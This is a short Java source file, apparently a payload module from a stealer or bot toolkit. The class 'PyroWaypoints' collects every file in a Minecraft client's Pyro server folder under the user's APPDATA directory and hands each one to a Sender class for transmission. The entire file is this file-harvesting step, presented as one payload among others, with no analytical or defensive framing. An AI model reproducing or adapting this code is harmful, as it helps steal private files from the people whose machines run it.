package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.FileUtil;

import java.io.File;

public final class PyroWaypoints implements Payload
{
    @Override
    public void execute() throws Exception
    {
        for (File file : FileUtil.getFiles(System.getenv("APPDATA") + "\\.minecraft\\Pyro\\server"))
        {
            Sender.send(file);
        }
    }
}
